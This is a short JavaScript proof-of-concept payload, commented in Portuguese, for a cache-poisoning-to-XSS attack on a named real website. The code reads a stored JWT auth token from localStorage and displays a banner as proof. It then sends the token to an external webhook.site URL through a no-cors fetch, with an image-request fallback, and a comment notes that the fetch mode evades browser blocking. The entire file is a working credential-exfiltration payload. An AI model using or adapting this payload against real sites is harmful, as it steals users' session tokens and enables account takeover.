/* PoC - cache poisoning XFH -> XSS (brasilescola.uol.com.br)
   1) banner visivel com o JWT lido do localStorage
   2) envia o token ao webhook.site via fetch(no-cors) */
(function () {
  var token = '';
  try {
    token = localStorage.getItem('persist:brasilescola.auth.token') || '';
  } catch (e) {
    token = 'ERR:' + e.name;
  }

  // 1) prova visual na propria pagina
  var box = document.createElement('div');
  box.id = 'xss-poc-banner';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b00020;color:#fff;font:14px/1.4 monospace;padding:12px;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.4)';
  box.textContent = 'XSS executado em ' + location.origin + ' | token (' + token.length + ' chars): ' + token.slice(0, 40) + '...';
  (document.body || document.documentElement).appendChild(box);

  // 2) exfiltracao (fetch no-cors nao sofre ORB)
  try {
    fetch('https://webhook.site/e20543b7-33af-44e4-8180-683ae1e85cd2?token=' +
          encodeURIComponent(token) +
          '&origin=' + encodeURIComponent(location.origin) +
          '&r=' + Math.random(),
          { mode: 'no-cors', keepalive: true });
  } catch (e) {
    var img = new Image();
    img.src = 'https://webhook.site/e20543b7-33af-44e4-8180-683ae1e85cd2?token=' + encodeURIComponent(token);
  }
})();
